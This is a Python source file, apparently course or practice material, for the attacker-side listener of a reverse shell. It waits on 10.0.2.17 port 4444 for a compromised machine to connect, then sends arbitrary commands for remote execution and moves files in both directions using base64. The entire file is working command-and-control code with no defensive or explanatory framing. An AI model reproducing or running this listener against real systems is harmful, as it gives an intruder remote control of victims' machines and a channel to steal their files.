import socket, json, base64

class Listener:
    def __init__(self, ip, port):
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((ip, port))
        listener.listen(0)
        print("[+] Waiting for incoming connection")
        self.connection, address = listener.accept()
        print("[+] Got a connection from " + str(address))

    def reliable_send(self, data):
        self.connection.send(json.dumps(data).encode())

    def reliable_receive(self):
        json_data = ""
        while True:
            try:
                json_data += self.connection.recv(1024).decode()
                return json.loads(json_data)  # Decode only up to null character
            except ValueError:
                continue

    def execute_remotly(self, command):
        self.reliable_send(command)
        if command[0] == "exit":
            self.connection.close()
            exit()
        return self.reliable_receive()

    def write_file(self, path, content):
        with open(path, "wb") as file:
            file.write(base64.b64decode(content))
        return "[+] Download Successful."

    def read_file(self, path):
        with open(path, "rb") as file:
            try:
                return base64.b64encode(file.read()).decode()  # Convert bytes to base64 encoded string
            except FileNotFoundError:
                print("File not found")

    def run(self):
        while True:
            command = input(">> ").split(" ")
            try:
                if command[0] == "upload":
                    file_content = self.read_file(command[1])
                    command.append(file_content)

                result = self.execute_remotly(command)

                if command[0] == "download" and "[-] Error" not in result:
                    result = self.write_file(command[1], result)
            except Exception:
                result = "[-] Error during command execution."    
            print(result)
            

my_listener = Listener("10.0.2.17", 4444)
my_listener.run()
